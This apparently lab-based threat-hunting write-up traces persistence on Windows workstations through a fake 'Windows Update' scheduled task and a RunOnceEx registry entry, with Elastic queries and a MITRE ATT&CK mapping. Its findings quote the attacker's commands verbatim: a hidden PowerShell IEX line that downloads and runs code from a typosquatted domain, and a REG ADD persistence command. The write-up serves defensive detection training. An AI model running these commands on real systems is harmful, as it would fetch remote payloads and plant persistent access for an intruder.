## Hunt Scenario 8 - Persistence Through Scheduled Tasks and Registry Run Keys

### Objective

Identify persistence mechanisms established by the attacker to retain access to compromised systems after the initial intrusion.

### Data Source

| Source | Index |
| :--- | :--- |
| Windows Event Logs | `winlogbeat-*` |
| Sysmon Registry Events | Event ID `13` |
| Scheduled Task Creation | Event ID `4698` |
| Date Investigated | `2023-07-03` |

---

### Investigation Part 1 - Scheduled Task Persistence

#### Hunting Hypothesis

An attacker may create scheduled tasks to periodically execute payloads or retrieve commands from a remote server.

#### Query

```text
host.name: WKSTN-* AND (winlog.event_id: 4698 OR (*schtasks* OR *Register-ScheduledTask*))
```

#### Fields Reviewed

- `winlog.computer_name`
- `user.name`
- `process.command_line`
- `winlog.event_id`
- `winlog.event_data.TaskName`

#### Findings

Several scheduled tasks were observed. Benign examples included:
- `OneDrive Reporting Task`
- `OneDrive Standalone Update Task`

However, one task immediately stood out:

**Suspicious Scheduled Task Details:**
- **Task Name:** `Windows Update`
- **Created On:** `WKSTN-2.threathunting.thm`
- **User:** `bill.hawkins`
- **Schedule:** Every minute

##### Command Observed

```text
schtasks /CREATE /TN "Windows Update"
```

The task launched `powershell.exe` with the following indicators:

```text
-hidden
-windowstyle hidden
-nologo
-noninteractive
-ep bypass
-nop
```

and executed:

```powershell
IEX ((New-Object Net.WebClient).DownloadString('http://www.oneedirve.xyz/321c3cf/INSTALL.txt'))
```

#### Evidence

![Scheduled Task Creation](scheduled-task-creation.jpg)

#### Analysis

Several characteristics indicate malicious persistence:

- **Malicious Naming:** The task is named `Windows Update` to blend into legitimate system tasks.
- **Hidden PowerShell Execution:** Observed evasion flags (`-windowstyle hidden`, `-ep bypass`, `-nop`) are frequently used to evade user detection and security controls.
- **Remote Payload Retrieval:** The task downloads content from `www.oneedirve.xyz` *(typosquatting of OneDrive)*, a domain infrastructure already linked to `certutil` downloads, `regsvr32` abuse, and Empire activity.
- **Scheduled Re-execution:** The task executes **every 1 minute**, ensuring continual attacker access.

---

#### Threat Hunter Assessment (Scheduled Task)

This scheduled task represents a confirmed persistence mechanism.

Even if:
- malware is terminated;
- user logs out;
- active sessions are lost;

the scheduled task will restore attacker access automatically.

---

### Investigation Part 2 - Registry-Based Persistence

#### Hunting Hypothesis

An attacker may modify Windows autorun registry keys to launch malware upon startup.

#### Initial Query

```text
host.name: WKSTN-* AND winlog.event_id: 13 
AND winlog.channel: Microsoft-Windows-Sysmon/Operational
```

This returned **1481 events**, making manual analysis difficult.

#### Refined Query

```text
host.name: WKSTN-*
AND winlog.event_id: 13
AND winlog.channel: Microsoft-Windows-Sysmon/Operational
AND registry.path: (*CurrentVersion\Run* OR *CurrentVersion\Explorer\User* OR *CurrentVersion\Explorer\Shell*)
```

#### Findings

One entry was highly suspicious:
- **Registry Path:** `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx\0001\Depend\1`
- **Registry Value:** `C:\Windows\Temp\installer.exe`

#### Evidence

![Registry Key Modification Listing](registry-key-modification-listing.jpg)

#### Why This Matters

The entry ensures the executable `C:\Windows\Temp\installer.exe` runs during system startup.

This file was previously identified as:
- downloaded via `certutil`;
- used during Execution activities;
- responsible for Windows Defender tampering.

---

### Investigation Part 3 - Registry Modification Attribution

#### Query

```text
host.name: WKSTN-* AND winlog.event_id: 13
AND winlog.channel: Microsoft-Windows-Sysmon/Operational
AND process.name: (reg.exe OR powershell.exe)
```

#### Findings

The modification was performed through `reg.exe`.

**Observed command:**

```text
REG ADD HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx\0001\Depend /v 1 /d "C:\Windows\Temp\installer.exe"
```

#### Evidence

![Registry Key Modification reg.exe](registry-key-modification-malicious-reg-exe.jpg)

#### Correlation Analysis

The persistence mechanism directly references `C:\Windows\Temp\installer.exe`, which was previously associated with:
- **Initial Access:** phishing-delivered malware
- **Execution:** `cmd.exe` activity and PowerShell execution
- **Defense Evasion:** Windows Defender tampering
- **Command & Control:** Empire framework activity

The same binary now establishes persistence.

---

### MITRE ATT&CK Mapping

| Tactic | Technique | ID |
| :--- | :--- | :--- |
| Persistence | Scheduled Task/Job | `T1053.005` |
| Persistence | Registry Run Keys / Startup Folder | `T1547.001` |
| Execution | Command and Scripting Interpreter: PowerShell | `T1059.001` |
| Command and Control | Ingress Tool Transfer | `T1105` |

---

### Threat Hunter Assessment

The investigation identified **two independent persistence mechanisms** deployed by the attacker:

- **Scheduled Task Persistence (`Windows Update`):**
  - Runs every minute
  - Hidden PowerShell execution
  - Downloads remote content
  - Contacts known malicious infrastructure

- **Registry-Based Persistence (`HKLM\...\RunOnceEx\0001\Depend\1`):**
  - Launches `C:\Windows\Temp\installer.exe`
  - Executes automatically at startup
  - Links directly to previously identified malware

The presence of multiple persistence methods demonstrates a deliberate effort to maintain long-term access and survive remediation attempts.
